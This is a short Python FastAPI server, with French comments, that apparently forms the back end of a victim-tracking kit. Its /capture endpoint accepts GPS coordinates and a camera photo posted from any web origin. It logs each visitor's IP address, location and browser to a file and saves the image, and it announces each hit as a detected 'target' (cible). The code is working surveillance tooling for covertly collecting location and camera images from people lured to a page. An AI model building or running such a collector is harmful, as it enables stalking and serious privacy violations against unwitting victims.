from fastapi import FastAPI, Request, UploadFile, File, Form
from fastapi.middleware.cors import CORSMiddleware
import os
import shutil
from datetime import datetime

app = FastAPI()

# Autoriser le JavaScript (CORS) à contacter l'API
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

UPLOAD_DIR = "captures"
if not os.path.exists(UPLOAD_DIR):
    os.makedirs(UPLOAD_DIR)

@app.post("/capture")
async def capture_endpoint(
    request: Request,
    latitude: str = Form(...),
    longitude: str = Form(...),
    camera_image: UploadFile = File(...)
):
    client_ip = request.client.host
    user_agent = request.headers.get("user-agent")
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    
    log_entry = f"[{timestamp}] IP: {client_ip} | GPS: {latitude}, {longitude} | UA: {user_agent}\n"
    print(f"\n[!] CIBLE DETECTEE :\n{log_entry}")
    
    log_path = os.path.join(os.getcwd(), "log.txt")
    with open(log_path, "a", encoding="utf-8") as log_file:
        log_file.write(log_entry)

    file_path = os.path.join(UPLOAD_DIR, f"capture_{timestamp}.jpg")
    with open(file_path, "wb") as buffer:
        shutil.copyfileobj(camera_image.file, buffer)

    return {"status": "success"}
